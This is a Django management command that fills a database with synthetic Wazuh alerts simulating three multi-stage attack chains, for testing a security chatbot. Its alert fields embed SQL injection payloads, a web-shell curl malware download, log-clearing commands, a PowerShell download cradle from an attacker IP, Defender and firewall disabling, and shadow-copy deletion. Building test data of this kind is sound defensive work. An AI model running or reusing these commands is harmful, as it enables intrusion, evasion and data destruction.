"""
Django Management Command: generate_test_scenario
==================================================
Generates THREE realistic, independent multi-stage attack chains for chatbot testing.

Your environment:
  Ubuntu VM   : agent_id=002, name=musawir-VMware-Virtual-Platform, ip=192.168.74.128
  Windows PC  : agent_id=001, name=DESKTOP-B4MJC0B,                ip=192.168.100.162
  HP Laptop   : agent_id=003, name=HP-Laptop,                      ip=192.168.100.47

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
CHAIN A  |  Attacker: 192.168.74.1  |  "SSH Brute-Force to Lateral Movement"
  Primary tactics: Reconnaissance -> Credential Access -> Initial Access ->
                   Discovery -> Persistence -> Privilege Escalation -> Lateral Movement
  Targets: Ubuntu VM (SSH), then pivots to Windows (RDP)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
CHAIN B  |  Attacker: 10.0.0.55  |  "Web Application Exploitation to Data Exfiltration"
  Primary tactics: Initial Access (web exploit) -> Execution (web shell) ->
                   Defense Evasion -> Collection -> Exfiltration
  Target: Ubuntu VM (web server port 80/443)
  Note: Different source IP, overlaps in time with Chain A — tests IP correlation
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
CHAIN C  |  Attacker: 185.220.101.12  (Tor exit node)  |  "Ransomware Deployment"
  Primary tactics: Initial Access (phishing/macro) -> Execution ->
                   Defense Evasion -> Credential Access -> Impact (encryption)
  Target: Windows PC (DESKTOP-B4MJC0B) and HP Laptop
  Note: Completely independent from A & B — different IP, different targets, different kill chain
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Run with:
    python manage.py generate_test_scenario
    python manage.py generate_test_scenario --clean   (wipe old test data first)
    python manage.py generate_test_scenario --chain A  (only Chain A)
    python manage.py generate_test_scenario --chain B  (only Chain B)
    python manage.py generate_test_scenario --chain C  (only Chain C)
"""

from django.core.management.base import BaseCommand
from django.utils import timezone
from datetime import timedelta
import uuid


# ── Your real agent details ────────────────────────────────────────────────────
UBUNTU_AGENT_ID   = '002'
UBUNTU_AGENT_NAME = 'musawir-VMware-Virtual-Platform'
UBUNTU_IP         = '192.168.74.128'

WINDOWS_AGENT_ID   = '001'
WINDOWS_AGENT_NAME = 'DESKTOP-B4MJC0B'
WINDOWS_IP         = '192.168.100.162'

HP_AGENT_ID   = '003'
HP_AGENT_NAME = 'HP-Laptop'
HP_IP         = '192.168.100.47'

# ── Attacker IPs ───────────────────────────────────────────────────────────────
ATTACKER_A = '192.168.74.1'       # Chain A — VMware host, same subnet as Ubuntu
ATTACKER_B = '10.0.0.55'          # Chain B — separate internal/DMZ host
ATTACKER_C = '185.220.101.12'     # Chain C — known Tor exit node (external)


def _id(prefix):
    return f'test-{prefix}-{uuid.uuid4().hex[:8]}'


class Command(BaseCommand):
    help = 'Generate 3 independent multi-stage attack chains for chatbot testing'

    def add_arguments(self, parser):
        parser.add_argument(
            '--clean',
            action='store_true',
            help='Delete all previous test scenario alerts before inserting new ones',
        )
        parser.add_argument(
            '--chain',
            choices=['A', 'B', 'C'],
            default=None,
            help='Generate only one specific chain (A, B, or C). Default: all three.',
        )

    def handle(self, *args, **options):
        from chat.models import WazuhAlert

        self.stdout.write('\n' + '=' * 70)
        self.stdout.write('Generating test attack scenarios...')
        self.stdout.write('=' * 70 + '\n')

        if options.get('clean'):
            deleted, _ = WazuhAlert.objects.filter(alert_id__startswith='test-').delete()
            if deleted:
                self.stdout.write(self.style.WARNING(f'Cleaned up {deleted} old test alerts.\n'))

        now   = timezone.now()
        chain = options.get('chain')
        total = 0

        if not chain or chain == 'A':
            total += self._chain_a(now)
        if not chain or chain == 'B':
            total += self._chain_b(now)
        if not chain or chain == 'C':
            total += self._chain_c(now)

        self.stdout.write('\n' + '=' * 70)
        self.stdout.write(self.style.SUCCESS(f'Done! Created {total} test alerts across all chains.'))
        self.stdout.write('=' * 70)
        self.stdout.write('\nTest queries for your chatbot:')
        self.stdout.write(f'  "investigate IP {ATTACKER_A}"')
        self.stdout.write(f'  "investigate IP {ATTACKER_B}"')
        self.stdout.write(f'  "investigate IP {ATTACKER_C}"')
        self.stdout.write('  "detect attack patterns in the last 24h"')
        self.stdout.write(f'  "show me the attack timeline for {ATTACKER_A}"')
        self.stdout.write(f'  "correlate alerts from {WINDOWS_AGENT_NAME}"')
        self.stdout.write('  "are there any ransomware indicators?"')
        self.stdout.write('  "what exfiltration activity happened today?"')
        self.stdout.write('  "show critical alerts from the last hour"')
        self.stdout.write('  "which attacker IPs have multiple kill-chain stages?"\n')

    # ══════════════════════════════════════════════════════════════════════════
    # CHAIN A — SSH Brute-Force to Lateral Movement
    # Attacker: 192.168.74.1   Time window: starts 90 min ago
    # Stages: Recon -> Credential Access -> Initial Access -> Discovery ->
    #         Persistence -> Privilege Escalation -> Lateral Movement
    # ══════════════════════════════════════════════════════════════════════════
    def _chain_a(self, now):
        from chat.models import WazuhAlert
        t = now - timedelta(minutes=90)
        n = 0
        self.stdout.write(self.style.HTTP_INFO(
            f'\n[Chain A] SSH Brute-Force -> Lateral Movement  (attacker: {ATTACKER_A})'
        ))

        # Stage 1 — Reconnaissance: port scan on Ubuntu (t+0 -> t+3 min)
        scan_ports = [22, 80, 443, 3306, 5432, 8080, 8443, 3389]
        for i, port in enumerate(scan_ports):
            WazuhAlert(
                alert_id=_id('a-recon'),
                timestamp=t + timedelta(seconds=i * 20),
                rule_id='40101', rule_level=6,
                rule_description=f'Network scan: multiple connection attempts to port {port}',
                rule_groups=['network', 'scan', 'anomaly'],
                mitre_id=['T1046'],
                mitre_tactic=['reconnaissance'],
                mitre_technique=['Network Service Discovery'],
                agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
                full_log=f'src={ATTACKER_A} dst={UBUNTU_IP} dport={port} flags=S proto=tcp',
                decoder_name='iptables', location='/var/log/syslog',
                raw_data={'data': {'src_ip': ATTACKER_A, 'dest_ip': UBUNTU_IP,
                                   'src_port': str(40000 + i), 'dest_port': str(port), 'proto': 'tcp'}},
            ).save()
            n += 1

        # Stage 2 — Credential Access: SSH brute force (t+5 -> t+15 min)
        usernames = ['root', 'admin', 'ubuntu', 'user', 'test', 'guest',
                     'deploy', 'ansible', 'pi', 'oracle', 'postgres', 'mysql']
        for i, username in enumerate(usernames):
            WazuhAlert(
                alert_id=_id('a-brute'),
                timestamp=t + timedelta(minutes=5, seconds=i * 30),
                rule_id='5710', rule_level=5,
                rule_description=f'sshd: Login attempt for non-existent user: {username} from {ATTACKER_A}',
                rule_groups=['syslog', 'sshd', 'authentication_failed'],
                mitre_id=['T1110'],
                mitre_tactic=['credential-access'],
                mitre_technique=['Brute Force'],
                agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
                full_log=f'Failed password for invalid user {username} from {ATTACKER_A} port {50000+i} ssh2',
                decoder_name='sshd', location='/var/log/auth.log',
                raw_data={'data': {'src_ip': ATTACKER_A, 'dest_ip': UBUNTU_IP,
                                   'src_port': str(50000 + i), 'dest_port': '22'}},
            ).save()
            n += 1

        # POSSIBLE BREAKIN ATTEMPT alert after many failures
        WazuhAlert(
            alert_id=_id('a-breakin'),
            timestamp=t + timedelta(minutes=11),
            rule_id='5712', rule_level=10,
            rule_description=f'sshd: POSSIBLE BREAKIN ATTEMPT! Multiple auth failures from {ATTACKER_A}',
            rule_groups=['syslog', 'sshd', 'authentication_failures'],
            mitre_id=['T1110'],
            mitre_tactic=['credential-access'],
            mitre_technique=['Brute Force'],
            agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
            full_log=f'sshd: POSSIBLE BREAKIN ATTEMPT! 12 failures from {ATTACKER_A}',
            decoder_name='sshd', location='/var/log/auth.log',
            raw_data={'data': {'src_ip': ATTACKER_A, 'dest_ip': UBUNTU_IP,
                               'src_port': '51200', 'dest_port': '22'}},
        ).save()
        n += 1

        # Stage 3 — Initial Access: successful SSH login (t+16 min)
        # Note: rule_level=3 intentionally LOW — only critical when correlated with brute force
        WazuhAlert(
            alert_id=_id('a-login'),
            timestamp=t + timedelta(minutes=16),
            rule_id='5715', rule_level=3,
            rule_description=f'sshd: Authentication success for user musawir from {ATTACKER_A}',
            rule_groups=['syslog', 'sshd', 'authentication_success'],
            mitre_id=['T1078'],
            mitre_tactic=['initial-access'],
            mitre_technique=['Valid Accounts'],
            agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
            full_log=f'Accepted password for musawir from {ATTACKER_A} port 52100 ssh2',
            decoder_name='sshd', location='/var/log/auth.log',
            raw_data={'data': {'src_ip': ATTACKER_A, 'dest_ip': UBUNTU_IP,
                               'src_port': '52100', 'dest_port': '22', 'user': 'musawir'}},
        ).save()
        n += 1

        # Stage 4 — Discovery: enumeration commands (t+17 min)
        cmds = [
            ('whoami',          'User identity enumeration'),
            ('id',              'User/group enumeration'),
            ('uname -a',        'OS kernel enumeration'),
            ('cat /etc/passwd', 'Local user account enumeration'),
            ('ifconfig',        'Network interface enumeration'),
            ('netstat -an',     'Active connections enumeration'),
            ('ps aux',          'Running processes enumeration'),
        ]
        for i, (cmd, desc) in enumerate(cmds):
            WazuhAlert(
                alert_id=_id('a-disc'),
                timestamp=t + timedelta(minutes=17, seconds=i * 15),
                rule_id='5402', rule_level=7,
                rule_description=f'Suspicious post-login command: {cmd} — {desc}',
                rule_groups=['syslog', 'commands', 'sshd'],
                mitre_id=['T1082', 'T1033'],
                mitre_tactic=['discovery'],
                mitre_technique=['System Information Discovery', 'System Owner/User Discovery'],
                agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
                full_log=f'Command "{cmd}" executed by musawir (session from {ATTACKER_A})',
                decoder_name='auditd', location='/var/log/audit/audit.log',
                raw_data={'data': {'src_ip': ATTACKER_A, 'dest_ip': UBUNTU_IP,
                                   'command': cmd, 'user': 'musawir'}},
            ).save()
            n += 1

        # Stage 5 — Persistence: new backdoor user (t+20 min)
        WazuhAlert(
            alert_id=_id('a-persist'),
            timestamp=t + timedelta(minutes=20),
            rule_id='5902', rule_level=8,
            rule_description='New user added to system: backdoor_user',
            rule_groups=['syslog', 'adduser', 'account_changed'],
            mitre_id=['T1136'],
            mitre_tactic=['persistence'],
            mitre_technique=['Create Account'],
            agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
            full_log='useradd: new user: name=backdoor_user, UID=1001, GID=1001',
            decoder_name='adduser', location='/var/log/auth.log',
            raw_data={'data': {'src_ip': ATTACKER_A, 'dest_ip': UBUNTU_IP, 'user': 'backdoor_user'}},
        ).save()
        n += 1

        # Stage 6 — Privilege Escalation: backdoor user added to sudo (t+21 min)
        WazuhAlert(
            alert_id=_id('a-privesc'),
            timestamp=t + timedelta(minutes=21),
            rule_id='5903', rule_level=10,
            rule_description='User added to privileged group sudo: backdoor_user',
            rule_groups=['syslog', 'adduser', 'account_changed'],
            mitre_id=['T1548'],
            mitre_tactic=['privilege-escalation'],
            mitre_technique=['Abuse Elevation Control Mechanism'],
            agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
            full_log='usermod: add backdoor_user to group sudo',
            decoder_name='adduser', location='/var/log/auth.log',
            raw_data={'data': {'src_ip': ATTACKER_A, 'dest_ip': UBUNTU_IP,
                               'user': 'backdoor_user', 'group': 'sudo'}},
        ).save()
        n += 1

        # Stage 7 — Lateral Movement: RDP scan + failed logins on Windows (t+30 min)
        WazuhAlert(
            alert_id=_id('a-rdpscan'),
            timestamp=t + timedelta(minutes=30),
            rule_id='40101', rule_level=6,
            rule_description=f'Multiple RDP connection attempts from {ATTACKER_A}',
            rule_groups=['network', 'scan', 'windows'],
            mitre_id=['T1021.001'],
            mitre_tactic=['lateral-movement'],
            mitre_technique=['Remote Desktop Protocol'],
            agent_id=WINDOWS_AGENT_ID, agent_name=WINDOWS_AGENT_NAME, agent_ip=WINDOWS_IP,
            full_log=f'src={ATTACKER_A} dst={WINDOWS_IP} dport=3389 flags=S proto=tcp',
            decoder_name='windows-eventlog', location='WinEvtLog',
            raw_data={'data': {'src_ip': ATTACKER_A, 'dest_ip': WINDOWS_IP,
                               'src_port': '55000', 'dest_port': '3389'}},
        ).save()
        n += 1

        for i, uname in enumerate(['Administrator', 'admin', 'musawir', 'user', 'Guest']):
            WazuhAlert(
                alert_id=_id('a-rdpfail'),
                timestamp=t + timedelta(minutes=32, seconds=i * 45),
                rule_id='60204', rule_level=5,
                rule_description=f'Windows: RDP Logon Failure for {uname} from {ATTACKER_A}',
                rule_groups=['windows', 'authentication_failed'],
                mitre_id=['T1021.001'],
                mitre_tactic=['lateral-movement'],
                mitre_technique=['Remote Desktop Protocol'],
                agent_id=WINDOWS_AGENT_ID, agent_name=WINDOWS_AGENT_NAME, agent_ip=WINDOWS_IP,
                win_event_id='4625', win_provider_name='Microsoft-Windows-Security-Auditing',
                full_log=f'Logon Failure: Account: {uname} Source: {ATTACKER_A} Logon Type: 10 (RemoteInteractive)',
                decoder_name='windows-eventlog', location='WinEvtLog',
                raw_data={'data': {'src_ip': ATTACKER_A, 'dest_ip': WINDOWS_IP, 'dest_port': '3389',
                                   'win': {'system': {'eventID': '4625',
                                                       'providerName': 'Microsoft-Windows-Security-Auditing'},
                                           'eventdata': {'ipAddress': ATTACKER_A, 'logonType': '10',
                                                         'targetUserName': uname}}}},
            ).save()
            n += 1

        self.stdout.write(self.style.SUCCESS(f'  Chain A complete: {n} alerts inserted'))
        self.stdout.write(f'  Stages: Recon -> Credential Access -> Initial Access -> Discovery -> Persistence -> PrivEsc -> Lateral Movement')
        return n

    # ══════════════════════════════════════════════════════════════════════════
    # CHAIN B — Web Application Exploit to Data Exfiltration
    # Attacker: 10.0.0.55   Time window: starts 75 min ago
    # Stages: Initial Access (SQLi) -> Execution (web shell) ->
    #         Defense Evasion -> Collection -> Exfiltration
    # ══════════════════════════════════════════════════════════════════════════
    def _chain_b(self, now):
        from chat.models import WazuhAlert
        t = now - timedelta(minutes=75)
        n = 0
        self.stdout.write(self.style.HTTP_INFO(
            f'\n[Chain B] Web Exploit -> Exfiltration  (attacker: {ATTACKER_B})'
        ))

        # Stage 1 — Initial Access: SQL injection probes (t+0 -> t+5 min)
        sqli_payloads = [
            "' OR '1'='1",
            "' UNION SELECT null,username,password FROM users--",
            "'; DROP TABLE users;--",
            "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects))--",
            "admin'--",
        ]
        for i, payload in enumerate(sqli_payloads):
            WazuhAlert(
                alert_id=_id('b-sqli'),
                timestamp=t + timedelta(seconds=i * 40),
                rule_id='31101', rule_level=7,
                rule_description=f'Web attack: SQL injection attempt detected in HTTP request',
                rule_groups=['web', 'attack', 'sql_injection'],
                mitre_id=['T1190'],
                mitre_tactic=['initial-access'],
                mitre_technique=['Exploit Public-Facing Application'],
                agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
                full_log=(
                    f'192.168.74.128 - - [GET /login.php?user={payload}] '
                    f'from {ATTACKER_B} port {60000+i} HTTP/1.1'
                ),
                decoder_name='apache', location='/var/log/apache2/access.log',
                raw_data={'data': {'src_ip': ATTACKER_B, 'dest_ip': UBUNTU_IP,
                                   'src_port': str(60000 + i), 'dest_port': '80',
                                   'url': f'/login.php?user={payload}', 'method': 'GET'}},
            ).save()
            n += 1

        # Stage 1b — Initial Access: successful login using SQLi bypass (t+6 min)
        WazuhAlert(
            alert_id=_id('b-bypass'),
            timestamp=t + timedelta(minutes=6),
            rule_id='31108', rule_level=10,
            rule_description='Web application: Authentication bypass via SQL injection confirmed',
            rule_groups=['web', 'attack', 'authentication_failed'],
            mitre_id=['T1190'],
            mitre_tactic=['initial-access'],
            mitre_technique=['Exploit Public-Facing Application'],
            agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
            full_log=(
                f'[ALERT] SQLi bypass: admin login from {ATTACKER_B} — '
                f'response 302 to /admin/dashboard.php'
            ),
            decoder_name='apache', location='/var/log/apache2/access.log',
            raw_data={'data': {'src_ip': ATTACKER_B, 'dest_ip': UBUNTU_IP,
                               'src_port': '61000', 'dest_port': '80',
                               'url': '/login.php', 'method': 'POST', 'status': '302'}},
        ).save()
        n += 1

        # Stage 2 — Execution: web shell uploaded and executed (t+9 -> t+15 min)
        webshell_cmds = [
            ('cmd=id',              'Web shell: id command executed'),
            ('cmd=cat /etc/passwd', 'Web shell: /etc/passwd read'),
            ('cmd=ls /var/www',     'Web shell: web directory listed'),
            ('cmd=ps aux',          'Web shell: process list retrieved'),
            ('cmd=curl http://10.0.0.55/malware.sh -o /tmp/m.sh', 'Web shell: malware download initiated'),
        ]
        for i, (cmd_param, desc) in enumerate(webshell_cmds):
            WazuhAlert(
                alert_id=_id('b-shell'),
                timestamp=t + timedelta(minutes=9, seconds=i * 75),
                rule_id='31166', rule_level=9,
                rule_description=desc,
                rule_groups=['web', 'attack', 'web_shell'],
                mitre_id=['T1059.004'],
                mitre_tactic=['execution'],
                mitre_technique=['Unix Shell'],
                agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
                full_log=(
                    f'[WARN] Web shell request: GET /uploads/shell.php?{cmd_param} '
                    f'from {ATTACKER_B}'
                ),
                decoder_name='apache', location='/var/log/apache2/access.log',
                raw_data={'data': {'src_ip': ATTACKER_B, 'dest_ip': UBUNTU_IP,
                                   'src_port': str(62000 + i), 'dest_port': '80',
                                   'url': f'/uploads/shell.php?{cmd_param}', 'method': 'GET'}},
            ).save()
            n += 1

        # Stage 3 — Defense Evasion: log clearing and process hiding (t+16 min)
        evasion_actions = [
            ('> /var/log/apache2/access.log',  'Apache access log cleared by attacker'),
            ('> /var/log/auth.log',             'Auth log cleared by attacker'),
            ('chmod 777 /tmp/m.sh',             'Malware script made executable'),
            ('unset HISTFILE',                  'Bash history disabled to evade forensics'),
        ]
        for i, (cmd, desc) in enumerate(evasion_actions):
            WazuhAlert(
                alert_id=_id('b-evasion'),
                timestamp=t + timedelta(minutes=16, seconds=i * 20),
                rule_id='550', rule_level=10,
                rule_description=f'Defense evasion: {desc}',
                rule_groups=['ossec', 'attack', 'rootcheck'],
                mitre_id=['T1070.002', 'T1222'],
                mitre_tactic=['defense-evasion'],
                mitre_technique=['Indicator Removal: Clear Linux or Mac System Logs',
                                 'File and Directory Permissions Modification'],
                agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
                full_log=f'Suspicious command via web shell: "{cmd}" (session from {ATTACKER_B})',
                decoder_name='ossec', location='/var/ossec/logs/alerts.log',
                raw_data={'data': {'src_ip': ATTACKER_B, 'dest_ip': UBUNTU_IP,
                                   'command': cmd}},
            ).save()
            n += 1

        # Stage 4 — Collection: database dump and file archiving (t+20 min)
        collection_actions = [
            ('mysqldump -u root -p app_db > /tmp/db_dump.sql', 'Database dump created'),
            ('tar czf /tmp/data.tar.gz /var/www/html/uploads', 'User files archived'),
            ('find / -name "*.conf" -exec cp {} /tmp/configs/ ;', 'Config files collected'),
        ]
        for i, (cmd, desc) in enumerate(collection_actions):
            WazuhAlert(
                alert_id=_id('b-collect'),
                timestamp=t + timedelta(minutes=20, seconds=i * 30),
                rule_id='5402', rule_level=8,
                rule_description=f'Data collection activity: {desc}',
                rule_groups=['syslog', 'commands', 'data_collection'],
                mitre_id=['T1560', 'T1005'],
                mitre_tactic=['collection'],
                mitre_technique=['Archive Collected Data', 'Data from Local System'],
                agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
                full_log=f'Command executed: {cmd}',
                decoder_name='auditd', location='/var/log/audit/audit.log',
                raw_data={'data': {'src_ip': ATTACKER_B, 'dest_ip': UBUNTU_IP, 'command': cmd}},
            ).save()
            n += 1

        # Stage 5 — Exfiltration: data sent to external host (t+25 min)
        exfil_actions = [
            ('/tmp/db_dump.sql',   '6.2 MB', 'Database dump exfiltrated via HTTP POST'),
            ('/tmp/data.tar.gz',   '18.5 MB','User files exfiltrated via HTTP POST'),
            ('/tmp/configs.tar.gz','1.1 MB', 'Config files exfiltrated via HTTP POST'),
        ]
        for i, (filename, size, desc) in enumerate(exfil_actions):
            WazuhAlert(
                alert_id=_id('b-exfil'),
                timestamp=t + timedelta(minutes=25, seconds=i * 45),
                rule_id='31530', rule_level=12,
                rule_description=f'CRITICAL: {desc} ({size}) to {ATTACKER_B}',
                rule_groups=['web', 'attack', 'data_exfiltration'],
                mitre_id=['T1041'],
                mitre_tactic=['exfiltration'],
                mitre_technique=['Exfiltration Over C2 Channel'],
                agent_id=UBUNTU_AGENT_ID, agent_name=UBUNTU_AGENT_NAME, agent_ip=UBUNTU_IP,
                full_log=(
                    f'OUTBOUND: POST http://{ATTACKER_B}:8080/upload '
                    f'file={filename} size={size} status=200'
                ),
                decoder_name='apache', location='/var/log/apache2/access.log',
                raw_data={'data': {'src_ip': UBUNTU_IP, 'dest_ip': ATTACKER_B,
                                   'src_port': str(55000 + i), 'dest_port': '8080',
                                   'file': filename, 'bytes': size, 'method': 'POST'}},
            ).save()
            n += 1

        self.stdout.write(self.style.SUCCESS(f'  Chain B complete: {n} alerts inserted'))
        self.stdout.write(f'  Stages: Initial Access (SQLi) -> Execution (web shell) -> Defense Evasion -> Collection -> Exfiltration')
        return n

    # ══════════════════════════════════════════════════════════════════════════
    # CHAIN C — Ransomware Deployment via Phishing
    # Attacker: 185.220.101.12 (Tor exit node)   Time window: starts 45 min ago
    # Stages: Initial Access (phishing) -> Execution (macro/PS) ->
    #         Defense Evasion -> Credential Access -> Impact (file encryption)
    # Targets: DESKTOP-B4MJC0B and HP-Laptop (two Windows machines)
    # ══════════════════════════════════════════════════════════════════════════
    def _chain_c(self, now):
        from chat.models import WazuhAlert
        t = now - timedelta(minutes=45)
        n = 0
        self.stdout.write(self.style.HTTP_INFO(
            f'\n[Chain C] Ransomware via Phishing  (attacker: {ATTACKER_C})'
        ))

        # Stage 1 — Initial Access: suspicious email attachment opened (t+0 min)
        # Windows PC is the first victim
        WazuhAlert(
            alert_id=_id('c-phish'),
            timestamp=t,
            rule_id='92201', rule_level=10,
            rule_description='Suspicious Office document opened: Invoice_March2026.docm (macro-enabled)',
            rule_groups=['windows', 'office', 'macro'],
            mitre_id=['T1566.001'],
            mitre_tactic=['initial-access'],
            mitre_technique=['Phishing: Spearphishing Attachment'],
            agent_id=WINDOWS_AGENT_ID, agent_name=WINDOWS_AGENT_NAME, agent_ip=WINDOWS_IP,
            win_event_id='4688', win_provider_name='Microsoft-Windows-Security-Auditing',
            full_log=(
                'Process created: WINWORD.EXE opened '
                'C:\\Users\\musawir\\Downloads\\Invoice_March2026.docm — '
                'document contains macros'
            ),
            decoder_name='windows-eventlog', location='WinEvtLog',
            raw_data={'data': {'src_ip': ATTACKER_C, 'dest_ip': WINDOWS_IP,
                               'win': {'system': {'eventID': '4688',
                                                   'providerName': 'Microsoft-Windows-Security-Auditing'},
                                       'eventdata': {'newProcessName': 'C:\\Program Files\\WINWORD.EXE',
                                                     'commandLine': 'WINWORD.EXE Invoice_March2026.docm'}}}},
        ).save()
        n += 1

        # Stage 2 — Execution: macro spawns PowerShell (t+1 min)
        ps_commands = [
            ('powershell -ep bypass -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(\'http://185.220.101.12/stage2.ps1\')"',
             'PowerShell download cradle — remote script execution'),
            ('powershell -c "Set-MpPreference -DisableRealtimeMonitoring $true"',
             'Windows Defender real-time monitoring disabled'),
            ('powershell -c "netsh advfirewall set allprofiles state off"',
             'Windows Firewall disabled via PowerShell'),
            ('powershell -c "vssadmin delete shadows /all /quiet"',
             'Volume Shadow Copies deleted — ransomware preparation'),
        ]
        for i, (cmd, desc) in enumerate(ps_commands):
            WazuhAlert(
                alert_id=_id('c-exec'),
                timestamp=t + timedelta(minutes=1, seconds=i * 25),
                rule_id='92300', rule_level=12,
                rule_description=f'Malicious PowerShell execution: {desc}',
                rule_groups=['windows', 'powershell', 'malware'],
                mitre_id=['T1059.001'],
                mitre_tactic=['execution'],
                mitre_technique=['Command and Scripting Interpreter: PowerShell'],
                agent_id=WINDOWS_AGENT_ID, agent_name=WINDOWS_AGENT_NAME, agent_ip=WINDOWS_IP,
                win_event_id='4104', win_provider_name='Microsoft-Windows-PowerShell',
                full_log=f'PowerShell script block logging: {cmd}',
                decoder_name='windows-eventlog', location='WinEvtLog',
                raw_data={'data': {'src_ip': ATTACKER_C, 'dest_ip': WINDOWS_IP,
                                   'win': {'system': {'eventID': '4104',
                                                       'providerName': 'Microsoft-Windows-PowerShell'},
                                           'eventdata': {'scriptBlockText': cmd}}}},
            ).save()
            n += 1

        # Stage 3 — Defense Evasion: AV/EDR tampering + process injection (t+4 min)
        evasion = [
            ('MsMpEng.exe terminated', 'Windows Defender process killed'),
            ('sc stop WinDefend',      'Windows Defender service stopped'),
            ('reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v svchost32 /t REG_SZ /d C:\\Windows\\Temp\\malware.exe',
             'Malware added to registry Run key (persistence)'),
        ]
        for i, (action, desc) in enumerate(evasion):
            WazuhAlert(
                alert_id=_id('c-evade'),
                timestamp=t + timedelta(minutes=4, seconds=i * 20),
                rule_id='18107', rule_level=10,
                rule_description=f'Defense evasion: {desc}',
                rule_groups=['windows', 'attack', 'defense_evasion'],
                mitre_id=['T1562.001', 'T1547.001'],
                mitre_tactic=['defense-evasion'],
                mitre_technique=['Impair Defenses: Disable or Modify Tools',
                                 'Boot or Logon Autostart Execution: Registry Run Keys'],
                agent_id=WINDOWS_AGENT_ID, agent_name=WINDOWS_AGENT_NAME, agent_ip=WINDOWS_IP,
                win_event_id='7036', win_provider_name='Service Control Manager',
                full_log=f'[CRITICAL] {action}',
                decoder_name='windows-eventlog', location='WinEvtLog',
                raw_data={'data': {'src_ip': ATTACKER_C, 'dest_ip': WINDOWS_IP,
                                   'win': {'system': {'eventID': '7036',
                                                       'providerName': 'Service Control Manager'},
                                           'eventdata': {'param1': action}}}},
            ).save()
            n += 1

        # Stage 4 — Credential Access: LSASS dump (t+7 min)
        WazuhAlert(
            alert_id=_id('c-lsass'),
            timestamp=t + timedelta(minutes=7),
            rule_id='92400', rule_level=12,
            rule_description='CRITICAL: LSASS memory dump detected — credential theft in progress',
            rule_groups=['windows', 'attack', 'credential_access'],
            mitre_id=['T1003.001'],
            mitre_tactic=['credential-access'],
            mitre_technique=['OS Credential Dumping: LSASS Memory'],
            agent_id=WINDOWS_AGENT_ID, agent_name=WINDOWS_AGENT_NAME, agent_ip=WINDOWS_IP,
            win_event_id='10', win_provider_name='Microsoft-Windows-Sysmon',
            full_log=(
                'Sysmon Event 10: ProcessAccess — '
                'SourceImage: C:\\Windows\\Temp\\malware.exe '
                'TargetImage: C:\\Windows\\System32\\lsass.exe '
                'GrantedAccess: 0x1fffff'
            ),
            decoder_name='windows-eventlog', location='WinEvtLog',
            raw_data={'data': {'src_ip': ATTACKER_C, 'dest_ip': WINDOWS_IP,
                               'win': {'system': {'eventID': '10',
                                                   'providerName': 'Microsoft-Windows-Sysmon'},
                                       'eventdata': {'sourceImage': 'malware.exe',
                                                     'targetImage': 'lsass.exe',
                                                     'grantedAccess': '0x1fffff'}}}},
        ).save()
        n += 1

        # Stage 4b — Credential Access spreads to HP Laptop via pass-the-hash (t+10 min)
        WazuhAlert(
            alert_id=_id('c-pth'),
            timestamp=t + timedelta(minutes=10),
            rule_id='60204', rule_level=8,
            rule_description=f'Pass-the-Hash authentication attempt from {WINDOWS_IP} to HP-Laptop',
            rule_groups=['windows', 'authentication_failed', 'credential_access'],
            mitre_id=['T1550.002'],
            mitre_tactic=['credential-access'],
            mitre_technique=['Use Alternate Authentication Material: Pass the Hash'],
            agent_id=HP_AGENT_ID, agent_name=HP_AGENT_NAME, agent_ip=HP_IP,
            win_event_id='4625', win_provider_name='Microsoft-Windows-Security-Auditing',
            full_log=(
                f'Logon Failure: Account: Administrator '
                f'Source: {WINDOWS_IP} Logon Type: 3 (Network) '
                'Auth: NTLM — possible pass-the-hash'
            ),
            decoder_name='windows-eventlog', location='WinEvtLog',
            raw_data={'data': {'src_ip': WINDOWS_IP, 'dest_ip': HP_IP, 'dest_port': '445',
                               'win': {'system': {'eventID': '4625',
                                                   'providerName': 'Microsoft-Windows-Security-Auditing'},
                                       'eventdata': {'ipAddress': WINDOWS_IP, 'logonType': '3',
                                                     'targetUserName': 'Administrator',
                                                     'authPackage': 'NTLM'}}}},
        ).save()
        n += 1

        # Stage 5 — Impact: ransomware file encryption starts on both machines (t+12 min)
        encryption_events = [
            (WINDOWS_AGENT_ID, WINDOWS_AGENT_NAME, WINDOWS_IP,
